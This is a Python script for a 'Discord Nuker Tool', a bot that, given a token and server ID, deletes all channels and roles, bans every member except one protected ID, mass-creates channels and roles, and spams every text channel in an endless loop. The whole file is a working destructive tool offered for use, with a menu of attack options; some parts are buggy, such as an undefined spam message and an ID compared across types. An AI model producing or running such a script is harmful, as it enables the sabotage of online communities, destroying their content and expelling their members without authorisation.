import discord
import random
import socket
import threading
import platform
from discord.ext import commands
import asyncio
import os
from colorama import Fore, Style, init
init(autoreset=True)

# تهيئة colorama
init(autoreset=True)

print("""\033[1;32m
███╗░░██╗██╗░░░██╗██╗░░██╗███████╗██████╗░
████╗░██║██║░░░██║██║░██╔╝██╔════╝██╔══██╗
██╔██╗██║██║░░░██║█████═╝░█████╗░░██████╔╝
██║╚████║██║░░░██║██╔═██╗░██╔══╝░░██╔══██╗
██║░╚███║╚██████╔╝██║░╚██╗███████╗██║░░██║
╚═╝░░╚══╝░╚═════╝░╚═╝░░╚═╝╚══════╝╚═╝░░╚═╝
""")

token = input("\033[1;34m Enter Your Token Bot:\033[1;30m")
server_id = input("\033[1;34m Please Enter Server ID:\033[1;30m")
protected_id = input("\033[1;34m Please Enter Your ID:\033[1;30m")

print("\033[1;32m Discord Nuker Tool Starting...")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

async def delete_channels(guild):
    for c in guild.channels:
        try: await c.delete(); print(Fore.GREEN + f"[+] Done Delete {c.name}")
        except: print(Fore.RED + f"[-] Error Delete {c.name}")

async def delete_roles(guild):
    for r in guild.roles:
        if r.name != "@everyone":
            try: await r.delete(); print(Fore.GREEN + f"[+] Done Delete {r.name}")
            except: print(Fore.RED + f"[-] Error Delete {r.name}")

async def ban_members(guild):
    for m in guild.members:
        if m.id != protected_id:
            try: await m.ban(); print(Fore.GREEN + f"[+] Done Ban {m.name}")
            except: print(Fore.RED + f"[-] Error Ban {m.name}")

async def create_channels(guild):
    create_channel_name = input("\033[1;34m Enter Channels Name:\033[1;30m")
    num_channels = int(input("\033[1;34m Enter Number of Channels:\033[1;30m"))
    for i in range(num_channels):
        try:
            await guild.create_text_channel(name=f"{create_channel_name}")
            print(f"[+] Created channel {create_channel_name}")
        except Exception as e:
            print(f"[-] Error creating channel {create_channel_name}")

async def create_roles(guild):
    create_role_name = input("\033[1;34m Enter Roles Name:\033[1;30m")
    num_roles = int(input("\033[1;34m Enter Number of Roles:\033[1;30m"))
    for i in range(num_roles):
        try:
            await guild.create_role(name=f"{create_role_name}")
            print(f"[+] Created role {create_role_name}")
        except Exception as e:
            print(f"[-] Error creating role {create_role_name}")

async def spam_channels(guild):
    while True:
        for c in guild.text_channels:
            try: await c.send(spam_message)
            except: pass
        await asyncio.sleep(1)
        
@bot.event
async def on_ready():
    guild = bot.guilds[0]
    while True:
        print("""\033[1;32m
███╗░░██╗██╗░░░██╗██╗░░██╗███████╗██████╗░
████╗░██║██║░░░██║██║░██╔╝██╔════╝██╔══██╗
██╔██╗██║██║░░░██║█████═╝░█████╗░░██████╔╝
██║╚████║██║░░░██║██╔═██╗░██╔══╝░░██╔══██╗
██║░╚███║╚██████╔╝██║░╚██╗███████╗██║░░██║
╚═╝░░╚══╝░╚═════╝░╚═╝░░╚═╝╚══════╝╚═╝░░╚═╝
╠════════════════════════════════════════════════════════╣
║ [1] Delete Channels                               ║
║ [2] Delete Roles                                ║
║ [3] Ban All                                 ║
║ [4] Create Channels                                   ║
║ [5] Create Roles                                    ║
║ [6] Spam All Channels                               ║
╚════════════════════════════════════════════════════════╝""")
        choice = input("\033[1;34m Enter Your Number Option:\033[1;30m")
        if choice == "1":
            await delete_channels(guild)
            input("\033[1;34m Press Enter to continue...\033[1;30m")
        elif choice == "2":
            await delete_roles(guild)
            input("\033[1;34m Press Enter to continue...\033[1;30m")
        elif choice == "3":
            await ban_members(guild)
            input("\033[1;34m Press Enter to continue...\033[1;30m")
        elif choice == "4":
            await create_channels(guild)
            input("\033[1;34m Press Enter to continue...\033[1;30m")
        elif choice == "5":
            await create_roles(guild)
            input("\033[1;34m Press Enter to continue...\033[1;30m")
        elif choice == "6":
            bot.loop.create_task(spam_channels(guild))
            input("\033[1;34m Press Enter to continue...\033[1;30m")
        else:
            print(Fore.RED + "Error")
            input("\033[1;34m Press Enter to continue...\033[1;30m")

bot.run(token)